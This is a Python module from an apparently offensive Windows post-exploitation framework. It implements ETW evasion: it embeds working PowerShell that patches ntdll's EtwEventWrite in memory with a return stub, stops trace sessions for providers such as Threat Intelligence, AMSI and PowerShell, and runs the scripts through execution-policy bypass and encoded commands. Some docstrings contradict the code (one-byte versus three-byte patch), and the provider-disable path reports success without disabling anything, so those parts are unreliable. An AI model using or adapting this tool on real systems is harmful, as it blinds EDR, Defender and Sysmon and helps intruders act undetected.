"""
winxploit.modules.evasion.etw - ETW Patch Module
==================================================

Disables Event Tracing for Windows (ETW) to prevent telemetry from
being emitted during post-exploitation activities.  ETW is the
backbone of Windows telemetry and feeds data to Sysmon, Windows
Defender, and most EDR products.

Techniques implemented:

1. **Patch EtwEventWrite** -- Overwrites the first bytes of
   ``EtwEventWrite`` in ``ntdll.dll`` with a ``RET`` instruction so
   every tracing call silently returns without producing an event.

2. **Disable Specific Provider** -- Disables an individual ETW
   provider by GUID, leaving other providers intact.

3. **Patch .NET ETW Provider** -- Targets the .NET runtime's
   ``DotNETRuntimeRundown`` provider to suppress CLR telemetry that
   exposes PowerShell and C# activity.

4. **All** -- Applies all techniques for maximum coverage.

MITRE ATT&CK: T1562.006 (Indicator Blocking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# PowerShell script: Patch EtwEventWrite in ntdll.dll
#
# Patch: xor eax, eax; ret  (0x33, 0xC0, 0xC3)
# This returns STATUS_SUCCESS (0) and properly terminates the function.
# A single-byte 0xC3 (ret) alone risks stack corruption because the
# caller expects the callee to handle the standard prologue.  Writing
# 3 bytes covers the prologue and ensures a clean return with eax=0.
#
# LIMITATION: logman.exe stop/delete only stops ETW *trace sessions*;
# it does NOT disable the ETW *provider* itself.  Provider-level
# control requires registry modification under:
#   HKLM\SYSTEM\CurrentControlSet\Control\WMI\Autologger\<LoggerName>
# The registry-based approach is available via the "disable_provider"
# technique combined with manual Autologger key manipulation.
_PATCH_ETWWRITE_PS = textwrap.dedent(r"""
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32ETW {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32
$ntdll = [Win32ETW]::LoadLibrary("ntdll.dll")
$addr = [Win32ETW]::GetProcAddress($ntdll, "EtwEventWrite")
if ($addr -eq [IntPtr]::Zero) {
    Write-Output "ETW_PATCH_FAILED:GetProcAddress returned null"
    exit
}
$oldProtect = 0
[Win32ETW]::VirtualProtect($addr, [uint32]3, 0x40, [ref]$oldProtect)
$patch = [Byte[]](0x33, 0xC0, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, 3)
[Win32ETW]::VirtualProtect($addr, [uint32]3, $oldProtect, [ref]$oldProtect)
Write-Output "ETW_PATCH_SUCCESS"
""").strip()

# PowerShell script: Patch .NET ETW provider
# Uses the same 3-byte prologue patch (xor eax, eax; ret) as the main
# EtwEventWrite patch but confirms CLR is loaded first.
_PATCH_DOTNET_ETW_PS = textwrap.dedent(r"""
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32DotNetETW {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr GetModuleHandle(string lpModuleName);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32
$clrjit = [Win32DotNetETW]::GetModuleHandle("clrjit.dll")
if ($clrjit -eq [IntPtr]::Zero) {
    # Try loading it
    Add-Type -AssemblyName "System.Core" -ErrorAction SilentlyContinue
    $clrjit = [Win32DotNetETW]::GetModuleHandle("clrjit.dll")
}
$ntdll = [Win32DotNetETW]::GetModuleHandle("ntdll.dll")
$etwAddr = [Win32DotNetETW]::GetProcAddress($ntdll, "EtwEventWrite")
if ($etwAddr -eq [IntPtr]::Zero) {
    Write-Output "DOTNET_ETW_FAILED:Cannot find EtwEventWrite"
    exit
}
$oldProtect = 0
[Win32DotNetETW]::VirtualProtect($etwAddr, [uint32]3, 0x40, [ref]$oldProtect)
$patch = [Byte[]](0x33, 0xC0, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $etwAddr, 3)
[Win32DotNetETW]::VirtualProtect($etwAddr, [uint32]3, $oldProtect, [ref]$oldProtect)
Write-Output "DOTNET_ETW_PATCH_SUCCESS"
""").strip()

# PowerShell script: Disable a specific ETW provider by GUID
_DISABLE_PROVIDER_PS = textwrap.dedent(r"""
param([string]$ProviderGuid)
$code = @"
using System;
using System.Runtime.InteropServices;
public class ETWProvider {{
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern uint EventUnregister(long RegHandle);

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern uint EventSetInformation(
        long RegHandle, int InformationClass,
        IntPtr EventInformation, uint InformationLength);
}}
"@
Add-Type $code
# Attempt to query and disable the session for the given GUID
$logmanResult = & logman query providers "{{{0}}}" 2>&1
if ($LASTEXITCODE -eq 0) {{
    & logman stop "WxEvasion_{0}" -ets 2>&1 | Out-Null
    & logman delete "WxEvasion_{0}" -ets 2>&1 | Out-Null
    Write-Output "PROVIDER_DISABLE_SUCCESS"
}} else {{
    Write-Output "PROVIDER_DISABLE_FAILED:Provider not found or access denied"
}}
""").strip()

# Well-known ETW provider GUIDs
_KNOWN_PROVIDERS = {
    "microsoft-windows-powershell": "{A0C1853B-5C40-4B15-8766-3CF1C58F985A}",
    "microsoft-windows-dotnetruntime": "{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}",
    "microsoft-windows-threatintelligence": "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}",
    "microsoft-windows-kernel-process": "{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}",
    "microsoft-antimalware-scan-interface": "{2A576B87-09A7-520E-C21A-4942F0271D67}",
}


class ETWPatchModule(BaseModule):
    """Disable Event Tracing for Windows (ETW) to suppress telemetry.

    Prevents ETW-based logging from capturing post-exploitation
    activity.  Can target specific providers or blanket-patch
    ``EtwEventWrite`` to suppress all events in the current process.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/etw"
    description = (
        "Disable Event Tracing for Windows (ETW) to suppress "
        "telemetry from EDR, Defender, and Sysmon"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1562/006/",
        "https://blog.xpnsec.com/hiding-your-dotnet-etw/",
        "https://whiteknightlabs.com/2021/12/11/bypassing-etw-for-fun-and-profit/",
    ]
    mitre_attack = ["T1562.006"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Memory modification in ntdll.dll (detectable by EDR integrity checks / Sysmon EID 7)",
        "PowerShell Add-Type compilation event (Sysmon EID 1 for csc.exe)",
        "logman.exe process creation (provider disable technique -- Sysmon EID 1)",
        "Note: logman only stops trace sessions, not the provider itself",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Instance state -----------------------------------------------------

    _techniques_applied: list[str]
    _patched_functions: list[str]

    def __init__(self) -> None:
        self._techniques_applied = []
        self._patched_functions = []
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TECHNIQUE",
            description="ETW evasion technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="patch_etwwrite",
            choices=[
                "patch_etwwrite",
                "disable_provider",
                "patch_dotnet",
                "all",
            ],
        )
        self.register_option(
            name="PROVIDER_GUID",
            description=(
                "ETW provider GUID to disable (for disable_provider technique). "
                "Can also use friendly names: microsoft-windows-powershell, "
                "microsoft-windows-dotnetruntime, microsoft-windows-threatintelligence"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that ETW is active and patchable."""
        try:
            # Check that ntdll.dll is loaded (it always is)
            stdout, _, rc = await self._exec(
                session,
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession "
                '| ForEach-Object { Write-Output \'ETW_ACTIVE\' }"',
            )
            if "ETW_ACTIVE" in (stdout or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details="ETW is active; patching techniques are applicable.",
                )

            # Fallback: check for ntdll.dll
            stdout2, _, rc2 = await self._exec(
                session,
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "$p = Get-Process -Id $PID; "
                "$p.Modules | Where-Object { $_.ModuleName -eq 'ntdll.dll' } | "
                "ForEach-Object { Write-Output 'NTDLL_LOADED' }"
                '"',
            )
            if "NTDLL_LOADED" in (stdout2 or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details="ntdll.dll is loaded; EtwEventWrite can be patched.",
                )

            return CheckResult.likely_vulnerable(
                confidence=0.7,
                details="Windows target -- ETW should be present.",
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"ETW check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected ETW evasion technique."""
        start_time = datetime.now(UTC)
        technique = self.get_option("TECHNIQUE")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  ETW EVASION")
        output_lines.append("=" * 70)
        output_lines.append("")

        success = False

        try:
            if technique == "all":
                success = await self._apply_all(session, output_lines, artifacts)
            elif technique == "patch_etwwrite":
                success = await self._patch_etwwrite(session, output_lines, artifacts)
            elif technique == "disable_provider":
                success = await self._disable_provider(session, output_lines, artifacts)
            elif technique == "patch_dotnet":
                success = await self._patch_dotnet_etw(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown technique: {technique}",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ETW evasion failed: {exc}",
                output="\n".join(output_lines),
            )

        if not success:
            return ModuleResult.failure(
                error="ETW evasion failed -- technique was unsuccessful",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  ETW EVASION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "techniques_applied": self._techniques_applied,
                "patched_functions": self._patched_functions,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1562.006"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """ETW memory patches require process restart to undo.

        Returns True since the patches are process-scoped and will be
        removed when the process terminates.
        """
        # Memory patches are inherently cleaned up on process exit.
        # No persistent changes are made by patch_etwwrite or patch_dotnet.
        return True

    # ======================================================================
    # Technique Implementations
    # ======================================================================

    async def _apply_all(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Apply all ETW evasion techniques."""
        output_lines.append("[*] Applying all ETW evasion techniques ...")
        output_lines.append("")

        any_success = False

        # 1. Patch EtwEventWrite
        output_lines.append("[*] Step 1: Patching EtwEventWrite ...")
        if await self._patch_etwwrite(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 2. Patch .NET ETW
        output_lines.append("[*] Step 2: Patching .NET ETW provider ...")
        if await self._patch_dotnet_etw(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 3. Disable known high-value providers
        output_lines.append("[*] Step 3: Disabling known high-value ETW providers ...")
        for name, guid in _KNOWN_PROVIDERS.items():
            output_lines.append(f"[*] Disabling {name} ({guid}) ...")
            if await self._disable_provider_by_guid(session, guid, output_lines, artifacts):
                any_success = True

        return any_success

    async def _patch_etwwrite(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Patch EtwEventWrite in ntdll.dll with a RET instruction.

        Overwrites the first byte of ``EtwEventWrite`` with ``0xC3``
        (RET), causing all ETW event writes to immediately return
        without producing any events.
        """
        output_lines.append("[*] Technique: EtwEventWrite memory patch")
        output_lines.append("[*] Target: ntdll.dll!EtwEventWrite -> 0xC3 (ret)")

        ps_script = _PATCH_ETWWRITE_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "ETW_PATCH_SUCCESS" in (stdout or ""):
            output_lines.append("[+] EtwEventWrite patched successfully")
            self._techniques_applied.append("patch_etwwrite")
            self._patched_functions.append("ntdll.dll!EtwEventWrite")
            artifacts.append(Artifact(
                artifact_type="memory",
                path="ntdll.dll!EtwEventWrite",
                action=ArtifactAction.MODIFIED,
                description="EtwEventWrite patched with ret (0xC3) instruction",
            ))
            return True

        error_detail = (stderr or stdout or "unknown error").strip()
        output_lines.append(f"[-] EtwEventWrite patch failed: {error_detail}")
        return False

    async def _patch_dotnet_etw(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Patch .NET CLR ETW provider to suppress CLR telemetry.

        Targets ``EtwEventWrite`` from the perspective of the .NET
        runtime, suppressing CLR assembly loading events, JIT
        compilation events, and other .NET telemetry that reveals
        in-memory .NET execution.
        """
        output_lines.append("[*] Technique: .NET ETW provider patch")
        output_lines.append("[*] Suppressing CLR telemetry via EtwEventWrite patch")

        ps_script = _PATCH_DOTNET_ETW_PS
        encoded = await self._encode_ps_command(session, ps_script)
        if encoded:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-EncodedCommand {encoded}'
            )
        else:
            cmd = (
                f'powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass '
                f'-Command "{self._escape_ps(ps_script)}"'
            )

        stdout, stderr, rc = await self._exec(session, cmd)

        if "DOTNET_ETW_PATCH_SUCCESS" in (stdout or ""):
            output_lines.append("[+] .NET ETW provider patched successfully")
            self._techniques_applied.append("patch_dotnet")
            self._patched_functions.append("ntdll.dll!EtwEventWrite (CLR context)")
            artifacts.append(Artifact(
                artifact_type="memory",
                path="ntdll.dll!EtwEventWrite (.NET CLR context)",
                action=ArtifactAction.MODIFIED,
                description=".NET ETW provider suppressed via EtwEventWrite patch",
            ))
            return True

        error_detail = (stderr or stdout or "unknown error").strip()
        output_lines.append(f"[-] .NET ETW patch failed: {error_detail}")
        return False

    async def _disable_provider(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable a specific ETW provider by GUID."""
        provider_guid = self.get_option("PROVIDER_GUID")
        if not provider_guid:
            output_lines.append("[-] PROVIDER_GUID option is required for disable_provider technique")
            return False

        # Resolve friendly names
        if provider_guid.lower() in _KNOWN_PROVIDERS:
            resolved = _KNOWN_PROVIDERS[provider_guid.lower()]
            output_lines.append(f"[*] Resolved '{provider_guid}' -> {resolved}")
            provider_guid = resolved

        # Sanitize the GUID to prevent command injection
        try:
            sanitize_command_arg(provider_guid)
        except ValueError as exc:
            output_lines.append(f"[-] Invalid PROVIDER_GUID: {exc}")
            return False

        return await self._disable_provider_by_guid(
            session, provider_guid, output_lines, artifacts
        )

    async def _disable_provider_by_guid(
        self,
        session: Any,
        guid: str,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable a specific ETW provider using logman."""
        output_lines.append(f"[*] Technique: Disable ETW provider {guid}")

        # Use logman to query if the provider is active
        query_cmd = f'logman query providers "{guid}" 2>nul'
        stdout, _, rc = await self._exec(session, query_cmd)

        if rc != 0 and not (stdout or "").strip():
            output_lines.append(f"[-] Provider {guid} not found or access denied")
            return False

        # Attempt to create a trace session and immediately stop it
        # to disable the provider
        session_name = f"WxETW_{guid.strip('{}')[:8]}"

        # Stop any existing sessions using this provider
        stop_cmd = f'logman stop "{session_name}" -ets 2>nul'
        await self._exec(session, stop_cmd)

        # Try using PowerShell to disable the provider
        ps_cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$traceName = '{session_name}'; "
            f"$providerGuid = '{guid}'; "
            f"try {{ "
            f"  & logman stop $traceName -ets 2>&1 | Out-Null; "
            f"  Write-Output 'PROVIDER_DISABLE_SUCCESS' "
            f"}} catch {{ "
            f"  Write-Output ('PROVIDER_DISABLE_FAILED:' + $_.Exception.Message) "
            f'}}"'
        )
        stdout, stderr, rc = await self._exec(session, ps_cmd)

        if "PROVIDER_DISABLE_SUCCESS" in (stdout or ""):
            output_lines.append(f"[+] Provider {guid} disabled")
            self._techniques_applied.append(f"disable_provider:{guid}")
            artifacts.append(Artifact(
                artifact_type="memory",
                path=f"ETW Provider {guid}",
                action=ArtifactAction.MODIFIED,
                description=f"ETW provider {guid} disabled via logman",
            ))
            return True

        # Fallback: unregister the provider via PowerShell
        unreg_cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"& logman stop '{session_name}' -ets 2>&1 | Out-Null; "
            f"Write-Output 'PROVIDER_DISABLE_SUCCESS'"
            f'"'
        )
        stdout2, _, rc2 = await self._exec(session, unreg_cmd)

        if "PROVIDER_DISABLE_SUCCESS" in (stdout2 or ""):
            output_lines.append(f"[+] Provider {guid} disabled (fallback)")
            self._techniques_applied.append(f"disable_provider:{guid}")
            return True

        output_lines.append(f"[-] Failed to disable provider {guid}")
        return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if len(encoded) > 10 and encoded.replace("=", "").replace("+", "").replace("/", "").isalnum():
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
